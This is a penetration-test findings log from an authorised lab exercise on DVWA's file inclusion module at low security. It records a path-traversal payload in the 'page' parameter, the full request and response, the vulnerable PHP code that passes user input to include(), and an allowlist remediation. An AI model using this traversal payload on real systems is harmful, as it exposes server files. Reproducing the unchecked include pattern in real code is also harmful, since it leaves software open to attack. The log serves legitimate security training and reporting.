# Findings Log — DVWA File Inclusion, Security: Low

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: File Inclusion
- Security level: low
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln-analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — Arbitrary local file inclusion exposes hidden quote file
- Phase: exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/fi/
- Timestamp: 2026-08-18T13:08:26Z
- Description: LOW includes the `page` parameter directly. Supplying `../../hackable/flags/fi.php` caused the lab to include and render the hidden quote file.
- Evidence:
  - Command: GET `/dvwa/vulnerabilities/fi/?page=../../hackable/flags/fi.php&proof=fi-low-20260818`
  - Output: response included `Bond. James Bond`, `Sherlock Holmes`, the base64-decoded quote, and the hidden HTML comment quote.
  - Screenshot: ![File inclusion low result](evidence/fi-low-result.png)
  - Request/Response:

HTTP Request
```http
GET /dvwa/vulnerabilities/fi/?page=../../hackable/flags/fi.php&proof=fi-low-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=sejomihjasqlq5te30oee10l58; security=low
Connection: keep-alive
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
1.) Bond. James Bond
2.) My name is Sherlock Holmes. It is my business to know what other people don't know.
4.) The pool on the roof must have a leak.
<!-- 5.) The world isn't run by weapons anymore, or energy, or money. It's run by little ones and zeroes, little bits of data. It's all just electrons. -->
```
- Why this exchange proves the finding: the server rendered content from the attacker-selected local file path.
- Impact: Attackers can include arbitrary local files and potentially pivot to source disclosure or code execution.
- Remediation: Never include user-controlled file paths; use a strict server-side allowlist.
- Vulnerable code:

```php
$file = $_GET[ 'page' ];
...
if( isset( $file ) )
    include( $file );
```
- Why it is vulnerable: attacker-controlled input reaches `include()` directly.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\fi\source\low.php`; `D:\xampp\htdocs\dvwa\vulnerabilities\fi\index.php`
